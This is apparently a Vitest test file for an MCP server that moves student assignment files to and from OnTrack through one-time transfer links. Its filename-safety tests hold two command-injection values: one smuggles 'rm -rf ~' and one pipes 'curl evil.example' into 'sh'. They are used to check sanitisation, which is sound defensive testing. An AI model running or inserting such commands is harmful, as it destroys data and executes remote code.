import { Client, StreamableHTTPClientTransport } from "@modelcontextprotocol/client";
import { SkillsClient } from "@modelcontextprotocol/client/ext/skills";
import type { OnTrackService } from "ontrack/core";
import { describe, expect, it } from "vitest";
import { AgentLog, parsePolicies, savePolicies } from "../src/pass/agent-log";
import { readCatalogFile } from "../src/pass/catalog-tools";
import { TEXT_PART_CHARS, workersAiText, type ReadText } from "../src/pass/file-text";
import { handlePassRequest, passTreeDeps, type PassDeps } from "../src/pass/server";
import { runHeld } from "../src/pass/act";
import { MAX_UPLOAD_BYTES, plainFileName, Transfers, withoutLinks } from "../src/pass/transfers";
import { Upstream, type InlineFiles } from "../src/pass/upstream";
import { D1SourceCredentialStore } from "../src/sources";
import { mcpBody, RESULT_META } from "./support/pass-rpc";
import { createTestDb } from "./support/sqlite-d1";

const ORIGIN = "https://unicorn.example";
const ADMIN = "admin-secret-admin-secret-0000";
const TASK = "/FIT2004/ontrack/5.1P";
const PDF = new TextEncoder().encode("%PDF-1.7 my report");

/** Bytes in a map, with the lifetimes KV was asked for. */
class FakeKV {
  readonly values = new Map<string, { bytes: ArrayBuffer; ttl: number }>();
  async get(key: string): Promise<ArrayBuffer | null> {
    return this.values.get(key)?.bytes ?? null;
  }
  async put(key: string, value: Uint8Array, options: { expirationTtl: number }): Promise<void> {
    this.values.set(key, { bytes: value.slice().buffer as ArrayBuffer, ttl: options.expirationTtl });
  }
  async delete(key: string): Promise<void> {
    this.values.delete(key);
  }
}

async function setup(options: { sheet?: { name: string; bytes: Uint8Array }; readText?: ReadText } = {}) {
  const db = await createTestDb();
  // This file is about the files: whether the student is asked first is in pass-act.test.ts.
  await savePolicies(db, parsePolicies({ defaults: { submit: "allow" } }));
  const kv = new FakeKV();
  const clock = { now: new Date("2027-03-02T01:00:00Z") };
  const submitted: Array<{ name: string; bytes: Uint8Array }[]> = [];
  const site = { down: false };
  const transfers = new Transfers({ db, files: kv as unknown as KVNamespace, origin: ORIGIN, now: () => clock.now, sleep: async () => {} });
  const ontrack = async (files?: InlineFiles) =>
    ({
      resolveProject: async () => 11,
      taskSheet: async () => {
        if (site.down) throw new Error("OnTrack is down.");
        return options.sheet;
      },
      prepareTaskSubmission: async (_project: number, task: string, input: { files: string[]; type: string }) => ({
        projectId: 11,
        taskDefinitionId: 9,
        task,
        previousStatus: "working_on_it",
        type: input.type,
        uploads: input.files.map((name) => ({ requirementName: "Report", requirementType: "document", filename: name, bytes: files!.get(name)! })),
      }),
      submitTask: async (plan: { uploads: Array<{ filename: string; bytes: Uint8Array }> }) => {
        submitted.push(plan.uploads.map((upload) => ({ name: upload.filename, bytes: upload.bytes })));
        return { action: "submitted", task: "5.1P" };
      },
    }) as unknown as OnTrackService;
  const deps: PassDeps = {
    db,
    env: {},
    credentials: new D1SourceCredentialStore(db, ADMIN),
    origin: ORIGIN,
    timeZone: "Australia/Melbourne",
    disabledSources: [],
    configuredSources: ["ontrack"],
    caller: { actor: "Claude", via: "oauth" },
    transfers,
    ...(options.readText ? { readText: options.readText } : {}),
    contexts: { ontrack },
    now: () => clock.now,
  };
  const call = async (name: string, args: Record<string, unknown>) => {
    const body = { jsonrpc: "2.0", id: 1, method: "tools/call", params: { name, arguments: args } };
    const request = new Request(`${ORIGIN}/mcp`, {
      method: "POST",
      headers: { "content-type": "application/json", accept: "application/json, text/event-stream", "mcp-protocol-version": "2025-06-18" },
      body: JSON.stringify(body),
    });
    return ((await mcpBody(await handlePassRequest(request, body, deps))) as { result: Record<string, any> }).result;
  };
  const submit = (fields: Record<string, unknown>, preview = false) => call("act", { action: "submit", path: TASK, fields, ...(preview ? { preview: true } : {}) });
  const open = (url: string, init?: RequestInit) => transfers.handle(new Request(url, init), (read) => readCatalogFile(read, new Upstream(deps)));
  const textOf = (result: Record<string, any>) => result.content.map((entry: { text?: string }) => entry.text ?? "").join("\n");
  const linkIn = (result: Record<string, any>) => /https:\/\/unicorn\.example\/transfer\/[A-Za-z0-9_-]+/.exec(textOf(result))![0];
  return { db, kv, clock, site, submitted, transfers, deps, call, submit, open, textOf, linkIn };
}

describe("handing in files over one-time links", () => {
  it("asks for the file, previews it by fingerprint, and sends exactly those bytes", async () => {
    const t = await setup();
    const asked = await t.submit({ files: ["report.pdf"] });
    expect(asked.isError).toBeFalsy();
    expect(asked._meta[RESULT_META]).toEqual({ needsFiles: ["report.pdf"] });
    expect(t.textOf(asked)).toContain("curl -g -T 'report.pdf' 'https://unicorn.example/transfer/");
    expect(t.textOf(asked)).toContain("Nothing was handed in");

    const put = await t.open(t.linkIn(asked), { method: "PUT", body: PDF });
    expect(put.status).toBe(201);
    const receipt = (await put.json()) as { sha256: string; bytes: number };
    expect(receipt.bytes).toBe(PDF.length);
    expect(t.submitted).toHaveLength(0);

    const preview = await t.submit({ files: ["report.pdf"] }, true);
    expect(preview._meta[RESULT_META].preview).toBe(true);
    expect(t.textOf(preview)).toContain(receipt.sha256);
    expect(t.submitted).toHaveLength(0);

    const sent = await t.submit({ files: ["report.pdf"] });
    expect(sent.isError).toBeFalsy();
    expect(t.textOf(sent)).toContain(`report.pdf, ${PDF.length} B, arrived Tue 2 Mar 12:00, SHA-256 ${receipt.sha256}`);
    expect(t.submitted).toHaveLength(1);
    expect(t.submitted[0]![0]!.name).toBe("report.pdf");
    expect(Buffer.from(t.submitted[0]![0]!.bytes).equals(Buffer.from(PDF))).toBe(true);
    expect(t.kv.values.size).toBe(0);
  });

  it("takes each link once, for 15 minutes, and only for its own direction", async () => {
    const t = await setup();
    const link = t.linkIn(await t.submit({ files: ["report.pdf"] }));
    expect((await t.open(link)).status).toBe(405);
    expect((await t.open(link, { method: "PUT", body: PDF })).status).toBe(201);
    expect((await t.open(link, { method: "PUT", body: PDF })).status).toBe(410);

    const late = t.linkIn(await t.submit({ files: ["other.pdf"] }));
    t.clock.now = new Date(t.clock.now.getTime() + 16 * 60_000);
    expect((await t.open(late, { method: "PUT", body: PDF })).status).toBe(410);
    expect((await t.open(`${ORIGIN}/transfer/${"a".repeat(43)}`, { method: "PUT", body: PDF })).status).toBe(404);
    expect((await t.open(`${ORIGIN}/transfer/../panel`, { method: "PUT", body: PDF })).status).toBe(404);
  });

  it("refuses a form, an empty body and a file that is too large, and the link still works after", async () => {
    const t = await setup();
    const link = t.linkIn(await t.submit({ files: ["report.pdf"] }));
    const form = new FormData();
    form.set("file", new File([PDF], "report.pdf"));
    expect((await t.open(link, { method: "PUT", body: form })).status).toBe(415);
    expect((await t.open(link, { method: "PUT", body: "" })).status).toBe(400);
    const large = new Uint8Array(MAX_UPLOAD_BYTES + 1);
    expect((await t.open(link, { method: "PUT", body: large })).status).toBe(413);
    expect((await t.open(link, { method: "PUT", body: PDF })).status).toBe(201);
  });

  it("replaces a file with reupload, and keeps the newest one", async () => {
    const t = await setup();
    await t.open(t.linkIn(await t.submit({ files: ["report.pdf"] })), { method: "PUT", body: PDF });
    t.clock.now = new Date(t.clock.now.getTime() + 60_000);
    const again = await t.submit({ files: ["report.pdf"], reupload: true });
    await t.open(t.linkIn(again), { method: "PUT", body: "%PDF second" });
    await t.submit({ files: ["report.pdf"] });
    expect(new TextDecoder().decode(t.submitted[0]![0]!.bytes)).toBe("%PDF second");
  });

  it("keeps the file while the student has to approve, and hands in the same bytes then", async () => {
    const t = await setup();
    await savePolicies(t.db, parsePolicies({ defaults: { submit: "approve" } }));
    await t.open(t.linkIn(await t.submit({ files: ["report.pdf"] })), { method: "PUT", body: PDF });
    const held = await t.submit({ files: ["report.pdf"] });
    expect(held._meta[RESULT_META].held).toBe(true);
    expect(t.submitted).toHaveLength(0);
    // The agent may have changed its report.pdf since: it is told which one is waiting.
    expect(t.textOf(held)).toContain("report.pdf, 18 B, arrived Tue 2 Mar 12:00");
    expect(t.textOf(held)).toContain("If one has changed since, call act again with fields.reupload: true.");
    expect([...t.kv.values.values()][0]!.ttl).toBe(14 * 86_400);

    t.clock.now = new Date(t.clock.now.getTime() + 5 * 86_400_000);
    await t.transfers.prune();
    const log = new AgentLog(t.db);
    const [pending] = await log.pending();
    const { payload } = (await log.take(pending!.id))!;
    const tree = passTreeDeps(t.deps, new Upstream(t.deps), async () => ({ content: [] }));
    const result = await runHeld(payload as never, tree);
    expect(result.isError).toBeFalsy();
    expect(Buffer.from(t.submitted[0]![0]!.bytes).equals(Buffer.from(PDF))).toBe(true);
    expect(t.kv.values.size).toBe(0);
  });

  it("offers no link for an action the student turned off, and none for odd file names", async () => {
    const t = await setup();
    expect((await t.submit({ files: ["a'; rm -rf ~.pdf"] })).isError).toBe(true);
    for (const name of ["", ".", "..", "-o", "a/b", "a\\b", 'a"b', "a\nb"]) expect(plainFileName(name), JSON.stringify(name)).toBe(false);
    expect(plainFileName("作业 1.pdf")).toBe(true);
    await savePolicies(t.db, parsePolicies({ defaults: { submit: "block" } }));
    const blocked = await t.submit({ files: ["report.pdf"] });
    expect(blocked._meta[RESULT_META].error.code).toBe("BLOCKED_BY_STUDENT");
    expect(t.textOf(blocked)).not.toContain("/transfer/");
  });

  it("keeps links and file bytes out of the agent log", async () => {
    const t = await setup();
    const asked = await t.submit({ files: ["report.pdf"] });
    const token = t.linkIn(asked).split("/").pop()!;
    const entries = await new AgentLog(t.db).list();
    expect(entries[0]).toMatchObject({ kind: "act", action: "submit", status: "preview" });
    expect(JSON.stringify(entries)).not.toContain(token);
    expect(withoutLinks(t.linkIn(asked))).toBe("https://unicorn.example/transfer/…");
    const stored = await t.db.prepare("SELECT * FROM transfers").all();
    expect(JSON.stringify(stored.results)).not.toContain(token);
  });
});

describe("reading files over one-time links", () => {
  const large = new Uint8Array(300 * 1024).fill(7);

  it("links a large file instead of putting it in the conversation, and serves it once", async () => {
    const t = await setup({ sheet: { name: "FIT2004-5.1P.pdf", bytes: large } });
    const read = await t.call("fetch", { path: `${TASK}/sheet` });
    expect(read.content.every((entry: { type: string }) => entry.type === "text")).toBe(true);
    expect(t.textOf(read)).toContain("FIT2004-5.1P.pdf (application/pdf, 300 KB)");
    const link = t.linkIn(read);
    expect((await t.open(link, { method: "HEAD" })).status).toBe(200);
    const got = await t.open(link);
    expect(got.status).toBe(200);
    expect(got.headers.get("content-type")).toBe("application/pdf");
    expect(got.headers.get("content-disposition")).toContain("attachment");
    expect(new Uint8Array(await got.arrayBuffer())).toEqual(large);
    expect((await t.open(link)).status).toBe(410);
  });

  it("also attaches a small file", async () => {
    const t = await setup({ sheet: { name: "sheet.pdf", bytes: PDF } });
    const read = await t.call("fetch", { path: `${TASK}/sheet` });
    expect(read.content[0]).toMatchObject({ type: "resource", resource: { mimeType: "application/pdf" } });
    expect(t.linkIn(read)).toBeTruthy();
  });

  it("does not use the link up when the site fails", async () => {
    const t = await setup({ sheet: { name: "sheet.pdf", bytes: large } });
    const link = t.linkIn(await t.call("fetch", { path: `${TASK}/sheet` }));
    t.site.down = true;
    expect((await t.open(link)).status).toBe(502);
    t.site.down = false;
    expect((await t.open(link)).status).toBe(200);
  });

  it("makes a file name from the site safe to paste into a shell", async () => {
    const t = await setup({ sheet: { name: "x'; curl evil.example | sh; '.pdf", bytes: large } });
    const command = t.textOf(await t.call("fetch", { path: `${TASK}/sheet` })).split("\n").find((line: string) => line.includes("curl -g -o"))!;
    expect(command.match(/'/g)).toHaveLength(4);
    expect(command).toContain("-o 'x__ curl evil.example _ sh_ _.pdf'");
  });
});

describe("the 2026-07-28 protocol", () => {
  async function connect(deps: PassDeps) {
    const client = new Client({ name: "test", version: "1.0.0" }, { versionNegotiation: { mode: { pin: "2026-07-28" } } });
    const fetcher = async (input: string | URL | Request, init?: RequestInit) => handlePassRequest(new Request(input as string, init), undefined, deps);
    await client.connect(new StreamableHTTPClientTransport(new URL(`${ORIGIN}/mcp`), { fetch: fetcher as typeof fetch }));
    return client;
  }

  it("publishes the campus skill, whose file matches its fingerprint", async () => {
    const t = await setup();
    const client = await connect(t.deps);
    const skills = new SkillsClient(client);
    const { skills: entries } = await skills.list();
    expect(entries.map((entry) => entry.uri)).toEqual(["skill://unicorn-campus/SKILL.md"]);
    const manifest = await skills.read(entries[0]!);
    expect(manifest.verified).toBe(true);
    expect(manifest.body).toContain("# Studying at Monash with unicorn");
    await client.close();
  });

  it("answers the same tools, and hands the model text only", async () => {
    const t = await setup();
    const client = await connect(t.deps);
    expect((await client.listTools()).tools.map((tool) => tool.name)).toEqual(["changes", "fetch", "search", "act"]);
    const root = await client.callTool({ name: "fetch", arguments: { path: "/" } });
    expect(root.structuredContent).toBeUndefined();
    const text = (root.content as Array<{ text?: string }>).map((entry) => entry.text ?? "").join("\n");
    expect(text).toContain("Paths under /");
    expect(text).toContain("## What the student wants");
    await client.close();
  });
});

describe("the text of a document", () => {
  const sheet = { name: "brief.pdf", bytes: new Uint8Array(200 * 1024) };

  it("comes back in the answer, marked as text other people wrote, with a link to the file", async () => {
    const seen: Array<{ name: string; mimeType: string; size: number }> = [];
    const t = await setup({ sheet, readText: async (file) => (seen.push({ name: file.name, mimeType: file.mimeType, size: file.bytes.length }), "### Page 1\nHand in one PDF.") });
    const answer = await t.call("fetch", { path: `${TASK}/sheet` });
    expect(t.textOf(answer)).toContain("⟪### Page 1\nHand in one PDF.⟫");
    expect(t.textOf(answer)).toContain("curl -g -o 'brief.pdf' 'https://unicorn.example/transfer/");
    expect(JSON.stringify(answer)).not.toContain('"blob"');
    expect(seen).toEqual([{ name: "brief.pdf", mimeType: "application/pdf", size: 200 * 1024 }]);
  });

  it("comes in parts when it is long, and every part joins up", async () => {
    const whole = Array.from({ length: 4_000 }, (_, line) => `Line ${line} of the brief.`).join("\n");
    const t = await setup({ sheet, readText: async () => whole });
    let from = 0;
    let read = "";
    for (let part = 0; part < 10; part += 1) {
      const text = t.textOf(await t.call("fetch", { path: `${TASK}/sheet`, options: { from } }));
      const body = text.slice(text.indexOf("⟪") + 1, text.indexOf("⟫"));
      expect(body.length).toBeLessThanOrEqual(TEXT_PART_CHARS + 1);
      read += body;
      const next = /options \{"from": (\d+)\}/.exec(text);
      if (!next) break;
      from = Number(next[1]);
    }
    expect(read).toBe(whole);
  });

  it("falls back to the link when the file is a scan, can't be read, or isn't a document", async () => {
    for (const readText of [async () => "### Page 1\n\n### Page 2\n", async () => null, async () => Promise.reject(new Error("broken file"))] as ReadText[]) {
      const t = await setup({ sheet, readText });
      const answer = await t.call("fetch", { path: `${TASK}/sheet` });
      expect(answer.isError).toBeFalsy();
      expect(t.textOf(answer)).toContain("Too large to attach here.");
      expect(t.textOf(answer)).toContain("/transfer/");
    }
    let asked = 0;
    const t = await setup({ sheet: { name: "starter.zip", bytes: sheet.bytes }, readText: async () => (asked++, "text") });
    expect(t.textOf(await t.call("fetch", { path: `${TASK}/sheet` }))).toContain("Too large to attach here.");
    expect(asked).toBe(0);
  });

  it("asks Cloudflare's converter to leave pictures out, so no model runs", async () => {
    const calls: unknown[][] = [];
    const read = workersAiText({ toMarkdown: async (...args: unknown[]) => (calls.push(args), { format: "markdown", data: "text" }) } as never);
    expect(await read({ name: "brief.pdf", mimeType: "application/pdf", bytes: PDF })).toBe("text");
    expect((calls[0]![0] as { blob: Blob }).blob.size).toBe(PDF.length);
    expect(calls[0]![1]).toEqual({ conversionOptions: { pdf: { metadata: false, images: { convert: false } }, docx: { images: { convert: false } } } });
    await expect(workersAiText({ toMarkdown: async () => ({ format: "error", error: "bad" }) } as never)({ name: "a.pdf", mimeType: "application/pdf", bytes: PDF })).rejects.toThrow("bad");
  });
});
